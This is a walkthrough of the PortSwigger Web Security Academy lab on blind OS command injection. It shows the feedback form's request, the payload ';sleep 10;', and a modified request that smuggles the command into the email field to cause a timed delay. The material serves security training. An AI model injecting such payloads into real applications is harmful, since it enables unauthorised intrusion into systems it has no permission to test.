---
title: "Blind Command Injection with Time Delay | PortSwigger"
description: >-
  Blind Command Injection with Time Delay notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: terminal
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Blind Command Injection with Time Delay

### Blind OS Command Injection with Output Redirection

{% embed URL="https://portswigger.net/web-security/os-command-injection/lab-blind-time-delays" %}

This lab presents a vulnerability to injection of system commands into feedback functionality. /
The application executes a shell command built from the data provided by the user. The output of this command ** does not appear in the HTTP response**, which makes it a blind injection. /
The objective is to exploit this flaw to cause a 10-second delay**.

#### **Analysis of the Form**

The  Submit feedback  page sends the following data:

<figure><img src="../../.gitbook/assets/image (311).png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
csrf=3dBtfZovWVNJXDv2aXCkmfAOSH9tQt7h&name=hello&email=hello%40gmail.com&subject=hello&message=hello1234
```
{% endcode %}

Since several fields are transmitted, the injection consists of ** adding a semicolon before and after the command**, so that it is interpreted separately by the shell.

Example payload to generate a delay:

```bash
;sleep 10;
```

#### **Champ Injectable**

The **email** field reacts to the injection: the answer actually takes **10 seconds**, proof that the command is executed.

Example of modified request:

{% code overflow="wrap" %}
```bash
csrf=3dBtfZovWVNJXDv2aXCkmfAOSH9tQt7h&name=hello&email=hello%40gmail.com;sleep 10 ;&subject=hello&message=hello1234
```
{% endcode %}
